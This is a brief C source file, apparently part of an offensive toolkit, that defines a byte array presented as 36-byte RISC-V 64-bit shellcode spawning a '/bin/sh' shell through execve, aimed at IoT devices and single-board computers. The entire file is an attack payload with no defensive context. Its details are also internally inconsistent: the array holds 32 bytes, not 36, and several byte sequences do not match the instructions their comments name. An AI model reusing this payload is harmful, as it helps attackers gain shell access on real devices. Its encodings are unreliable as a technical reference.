/*
 * RISC-V (RV64I) execve("/bin/sh") shellcode
 * 36 bytes — works on Linux RISC-V 64-bit (newer IoT, SBCs)
 */
#include "../include/leviathan.h"

const u8 payload_riscv64[] = {
    /* li a7, 221 (execve syscall number on RISC-V) */
    0xDD, 0x00, 0x00, 0x01,  /* addi a7, zero, 0xDD */
    /* la a0, "binsh" (pc-relative: auipc + addi) */
    0x00, 0x00, 0x05, 0x17,  /* auipc a0, 0x5 */
    0x04, 0x00, 0x05, 0x13,  /* addi a0, a0, 4 */
    /* li a1, 0 (argv = NULL) */
    0x00, 0x00, 0x05, 0x13,
    /* li a2, 0 (envp = NULL) */
    0x00, 0x00, 0x06, 0x13,
    /* ecall */
    0x73, 0x00, 0x00, 0x00,
    /* "/bin/sh\0" */
    0x2F, 0x62, 0x69, 0x6E,
    0x2F, 0x73, 0x68, 0x00
};
